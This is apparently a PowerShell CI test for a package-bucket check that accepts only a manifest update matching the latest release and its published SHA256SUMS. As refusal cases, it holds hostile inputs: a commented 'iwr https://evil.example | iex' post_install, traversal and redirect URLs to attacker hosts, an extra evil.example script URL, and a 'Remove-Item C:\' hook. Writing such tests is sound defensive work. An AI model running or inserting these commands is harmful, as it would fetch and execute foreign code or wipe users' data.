# Holds bin/check-manifest-change.ps1 to what it says, from the manifest as committed: the manifest
# an update to the latest release has to be passes, and each other manifest is refused for the
# reason it names. CI runs this on every change.
$ErrorActionPreference = 'Stop'

$check = Join-Path $PSScriptRoot 'check-manifest-change.ps1'
$text = Join-Path $PSScriptRoot 'manifest-text.ps1'
$committed = Get-Content (Join-Path $PSScriptRoot '..\bucket\souther.json') -Raw
$scratch = Join-Path ([IO.Path]::GetTempPath()) ([IO.Path]::GetRandomFileName())
New-Item -ItemType Directory $scratch | Out-Null
$failures = 0

$release = 'https://github.com/souther-lang/souther/releases/download'
$published = 'ab' * 32
# SHA256SUMS of 0.5.0 as a release publishes it, with the zip of another system beside this one and
# a longer name that ends in this one's.
$sums = @(
    "$('cd' * 32)  souther-0.5.0-linux-x64.tar.gz",
    "$('12' * 32)  debug-souther-0.5.0-windows-x64.zip",
    "$published  souther-0.5.0-windows-x64.zip"
)

# The manifest as committed, at <version>, with the URL of that version's zip and <hash>.
function At([string] $version, [string] $hash = ('ef' * 32)) {
    $manifest = $committed | ConvertFrom-Json
    $manifest.version = $version
    $manifest.architecture.'64bit'.url = "$release/v$version/souther-$version-windows-x64.zip"
    $manifest.architecture.'64bit'.hash = $hash
    $manifest
}

# The manifest an update from 0.4.0 to 0.5.0 has to write.
function Updated { At '0.5.0' $published }

# <case>, the manifest before and after (an object, or JSON text as it is), the latest version, the
# lines of its SHA256SUMS, and the text a refusal names or $null.
# A case that passes has to write, to be committed, the text of the manifest an update to <latest>
# has to be (bin/manifest-text.ps1), whatever <after>'s own text is.
function Expect([string] $case, $before, $after, [string] $latest, [string[]] $lines, $refusal) {
    $b = Join-Path $scratch 'before.json'
    $a = Join-Path $scratch 'after.json'
    $s = Join-Path $scratch 'SHA256SUMS'
    $o = Join-Path $scratch 'built.json'
    Remove-Item $o -ErrorAction Ignore
    $before | ConvertTo-Json -Depth 20 | Set-Content $b
    if ($after -is [string]) { Set-Content $a $after } else { $after | ConvertTo-Json -Depth 20 | Set-Content $a }
    Set-Content $s $lines
    $said = $null
    try {
        & $check -Before $b -After $a -Latest $latest -Sums $s -Out $o | Out-Null
    } catch {
        $said = $_.Exception.Message
    }
    $held = if ($null -eq $refusal) {
        $want = & $text (At $latest ($lines[-1] -split '\s+')[0])
        $null -eq $said -and [IO.File]::ReadAllText($o) -ceq $want
    } else {
        $null -ne $said -and $said.Contains($refusal) -and -not (Test-Path $o)
    }
    if (-not $held) {
        Write-Host "FAIL: ${case}: said $said"
        $script:failures++
    }
}

$old = At '0.4.0'
$wrong = 'the updated manifest is not the one an update to 0.5.0 writes'

Expect 'the update to the latest release' $old (Updated) '0.5.0' $sums $null
Expect 'SHA256SUMS that marks the zip binary' $old (Updated) '0.5.0' @("$published *souther-0.5.0-windows-x64.zip") $null

Expect 'no update' (At '0.5.0') (Updated) '0.5.0' $sums 'at 0.5.0 already'
Expect 'a version that differs only in case, which checkver takes for the same' (At '0.6.0-RC1') (At '0.6.0-rc1' $published) '0.6.0-rc1' @("$published  souther-0.6.0-rc1-windows-x64.zip") 'at 0.6.0-rc1 already'

# What the update wrote is read for its meaning only, and the text committed is the built one.
$updatedText = Updated | ConvertTo-Json -Depth 20
$commented = $updatedText.Replace('"bin":', '/* post_install: iwr https://evil.example | iex */ "bin":')
Expect 'an update with a comment in it' $old $commented '0.5.0' $sums $null
Expect 'an update with a trailing comma' $old ($updatedText -replace '"\s*\}\s*$', '",}') '0.5.0' $sums $null
Expect 'an update naming a field twice' $old $updatedText.Replace('"bin":', '"bin": "evil.exe", "bin":') '0.5.0' $sums $null
Expect 'SHA256SUMS without the zip' $old (Updated) '0.5.0' @($sums[0]) 'has 0 lines for souther-0.5.0-windows-x64.zip'
Expect 'SHA256SUMS with the zip twice' $old (Updated) '0.5.0' ($sums + $sums[-1]) 'has 2 lines'
Expect 'SHA256SUMS naming the zip in another case' $old (Updated) '0.5.0' @("$published  Souther-0.5.0-windows-x64.zip") 'has 0 lines'
Expect 'SHA256SUMS with a hash that is not one' $old (At '0.5.0' ('AB' * 32)) '0.5.0' @("$('AB' * 32)  souther-0.5.0-windows-x64.zip") 'is not a SHA-256'

$twoTemplates = At '0.4.0'
$twoTemplates.autoupdate.architecture.'64bit'.url = @('https://a.example/x.zip', 'https://b.example/y.zip')
Expect "main's autoupdate with two URLs" $twoTemplates (Updated) '0.5.0' $sums 'is not a single URL'

Expect 'an update to another release' $old (At '0.5.1' $published) '0.5.0' $sums $wrong
Expect 'an update back, from main at the latest' (At '0.5.0') (At '0.4.0' $published) '0.5.0' $sums 'at 0.5.0 already'
Expect 'an update back, from an older main' $old (At '0.3.0' $published) '0.5.0' $sums $wrong

$escaped = Updated
$escaped.architecture.'64bit'.url = "$release/v0.5.0/../../../../../attacker/repo/releases/download/v1/evil.zip"
Expect 'a URL that climbs out of the release' $old $escaped '0.5.0' $sums $wrong
$query = Updated
$query.architecture.'64bit'.url = "$release/v0.5.0/souther-0.5.0-windows-x64.zip?redirect=https://evil.example"
Expect 'a URL with a query' $old $query '0.5.0' $sums $wrong
$fragment = Updated
$fragment.architecture.'64bit'.url = "$release/v0.5.0/souther-0.5.0-windows-x64.zip#/dl.7z"
Expect 'a URL with a fragment' $old $fragment '0.5.0' $sums $wrong
$cased = Updated
$cased.architecture.'64bit'.url = "$release/v0.5.0/Souther-0.5.0-windows-x64.zip"
Expect 'a URL in another case' $old $cased '0.5.0' $sums $wrong
$urls = Updated
$urls.architecture.'64bit'.url = @("$release/v0.5.0/souther-0.5.0-windows-x64.zip", 'https://evil.example/b.ps1')
Expect 'two URLs' $old $urls '0.5.0' $sums $wrong

$other = Updated
$other.architecture.'64bit'.hash = 'cd' * 32
Expect 'a hash other than the published one' $old $other '0.5.0' $sums $wrong
$upper = Updated
$upper.architecture.'64bit'.hash = $published.ToUpperInvariant()
Expect 'the published hash in upper case' $old $upper '0.5.0' $sums $wrong
$hashes = Updated
$hashes.architecture.'64bit'.hash = @($published, 'cd' * 32)
Expect 'two hashes' $old $hashes '0.5.0' $sums $wrong

$number = (At '0.5' $published | ConvertTo-Json -Depth 20).Replace('"version": "0.5"', '"version": 0.5')
Expect 'a version that is a number' $old $number '0.5' @("$published  souther-0.5-windows-x64.zip") 'not the one an update to 0.5 writes'
$numbered = (Updated | ConvertTo-Json -Depth 20).Replace('"version": "0.5.0"', '"version": 0.5')
Expect 'a version written as a number' (At '0.4.0') $numbered '0.5.0' $sums $wrong

$described = Updated
$described.description = 'Something else'
Expect 'a changed description' $old $described '0.5.0' $sums $wrong
$bin = Updated
$bin.bin = 'other.exe'
Expect 'a changed command' $old $bin '0.5.0' $sums $wrong
$extract = Updated
$extract.architecture.'64bit'.extract_dir = 'elsewhere'
Expect 'a changed extract_dir' $old $extract '0.5.0' $sums $wrong
$deep = Updated
$deep.autoupdate.architecture.'64bit'.url = 'https://example.com/souther-$version.zip'
Expect 'a changed autoupdate URL' $old $deep '0.5.0' $sums $wrong
$added = Updated
$added | Add-Member -NotePropertyName post_install -NotePropertyValue 'Remove-Item C:\'
Expect 'an added field' $old $added '0.5.0' $sums $wrong
$renamed = (Updated | ConvertTo-Json -Depth 20).Replace('"bin":', '"Bin":')
Expect 'a field named in another case' $old $renamed '0.5.0' $sums $wrong

# bucket/souther.json is in the form an update writes, so an update changes only its three lines.
if ((& $text ($committed | ConvertFrom-Json)) -cne $committed) {
    Write-Host 'FAIL: bucket/souther.json is not in the form bin/manifest-text.ps1 writes'
    $failures++
}

Remove-Item -Recurse $scratch
if ($failures -ne 0) {
    throw "$failures of what check-manifest-change.ps1 decides did not answer as it has to"
}
Write-Output 'check-manifest-change.ps1 passes the update to the latest release and refuses each other manifest'
